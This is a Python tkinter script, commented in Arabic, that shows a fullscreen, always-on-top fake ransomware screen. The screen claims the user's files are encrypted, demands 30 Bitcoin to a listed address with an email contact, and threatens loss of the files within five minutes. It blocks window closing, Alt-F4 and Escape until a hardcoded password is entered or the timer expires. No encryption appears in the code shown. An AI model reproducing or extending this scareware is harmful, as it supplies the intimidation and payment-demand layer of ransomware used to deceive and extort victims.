import tkinter as tk
from tkinter import font
from PIL import Image, ImageTk
import time
import socket


PASSWORD = "123"
DURATION = 5 * 60  # وقت التايمر
IMAGE_PATH = "no-bg.png"  # ← ضع الصورة في نفس المجلد


class LockScreen:
    def __init__(self, root):
        self.root = root
        self.end_time = time.time() + DURATION

        # واجهة الشاشة
        root.title("Locker")
        root.attributes("-fullscreen", True)
        root.attributes("-topmost", True)
        root.config(bg="#8b1a1a")  # أحمر هادي
        root.protocol("WM_DELETE_WINDOW", self.block)

        # خطوط
        self.big_font = font.Font(size=25, weight="bold")
        self.mid_font = font.Font(size=42, weight="bold")
        self.small_font = font.Font(size=15, weight="bold")

        # -------------------------
        # كلمة العنوان الرئيسية
        # -------------------------
        self.header = tk.Label(
            root,
            text="Ooops your important files are encrypted!",
            fg="white",
            bg="#8b1a1a",
            font=self.big_font
        )
        self.header.pack(pady=45)

        # -------------------------
        # إطار المحتوى 3 أعمدة
        # -------------------------
        content_frame = tk.Frame(root, bg="#8b1a1a")
        content_frame.pack(expand=True)

        # -------------------------
        # اليسار: باسورد + زر فتح
        # -------------------------
        left_box = tk.Frame(content_frame, bg="#8b1a1a")
        left_box.grid(row=0, column=0, padx=80)

        tk.Label(
            left_box,
            text=" Enter Key to Unlock ",
            fg="white", bg="#8b1a1a",
            font=self.small_font
        ).pack()

        self.pw_entry = tk.Entry(
            left_box, show="*", width=16,
            font=self.small_font, justify="center"
        )
        self.pw_entry.pack(pady=15)
        self.pw_entry.focus()

        tk.Button(
            left_box, text="Unlock",
            command=self.try_unlock,
            font=self.small_font,
            bg="#ffffff",
            fg="#8b1a1a",
            width=12,
            height=1
        ).pack()

        self.error_label = tk.Label(
            left_box,
            text="",
            fg="#ffdddd",
            bg="#8b1a1a",
            font=self.small_font
        )
        self.error_label.pack(pady=10)

        # -------------------------
        # المنتصف صورة + تايمر
        # -------------------------
        mid_box = tk.Frame(content_frame, bg="#8b1a1a")
        mid_box.grid(row=0, column=1, padx=40)

        # عرض الصورة
        try:
            img = Image.open(IMAGE_PATH)
            img = img.resize((390, 390))  # حجم الصورة الجديد
            self.image_photo = ImageTk.PhotoImage(img)

            self.img_label = tk.Label(mid_box, image=self.image_photo, bg="#8b1a1a")
            self.img_label.pack(pady=25)

        except:
            tk.Label(
                mid_box,
                text="⚠️  not found",
                fg="white", bg="#8b1a1a",
                font=self.small_font
            ).pack(pady=100)

        # تايمر
        self.timer_label = tk.Label(
            mid_box,
            text="00:00",
            fg="white",
            bg="#8b1a1a",
            font=self.mid_font
        )
        self.timer_label.pack(pady=25)

        # -------------------------
        # النص الكبير يمين التايمر
        # -------------------------
        right_box = tk.Frame(content_frame, bg="#8b1a1a")
        right_box.grid(row=0, column=2, padx=60, pady=20, sticky="n")

        tk.Label(
            right_box,
            text=(
                "To recover your files, please follow these steps..\n"
                "------------------------------\n"
                "Send 30 Bitcoin to this address for Paynes: 1265uRq6fKXovZPFExE7Hp6FJ3RoKds3T3\n"
                "______________________________\n"
                "Send me a screenshot of the transfer and I will send you a key to recover your files. Gmail for connected : md.cyberx@gmail.com\n"
                "-------------------------------\n"
                "If you do not pay within 5 minutes, your files will be lost forever!"
            ),
            fg="black",
            bg="white",
            font=self.small_font,
            justify="left",
            wraplength=410,
            bd=3,
            padx=12,
            pady=12
        ).pack(padx=10, pady=10)

        # تحديث التايمر
        self.update_timer()

        # منع الخروج
        root.bind("<Alt-F4>", lambda e: "break")
        root.bind("<Escape>", lambda e: "break")

    def block(self):
        """منع الإغلاق"""
        pass

    def format_time(self):
        remaining = int(self.end_time - time.time())
        remaining = max(0, remaining)
        m = remaining // 60
        s = remaining % 60
        return f"{m:02d}:{s:02d}"

    def update_timer(self):
        """تحديث التايمر كل ثانية"""
        self.timer_label.config(text=self.format_time())

        if time.time() >= self.end_time:
            self.close()
            return

        self.root.after(1000, self.update_timer)

    def try_unlock(self):
        """التحقق من الباسورد"""
        if self.pw_entry.get() == PASSWORD:
            self.close()
        else:
            self.error_label.config(text="❌ باسورد غير صحيح")
            self.pw_entry.delete(0, tk.END)

    def close(self):
        """إغلاق النافذة"""
        try:
            self.root.destroy()
        except:
            pass


# تشغيل البرنامج
if __name__ == "__main__":
    root = tk.Tk()
    LockScreen(root)
    root.mainloop()
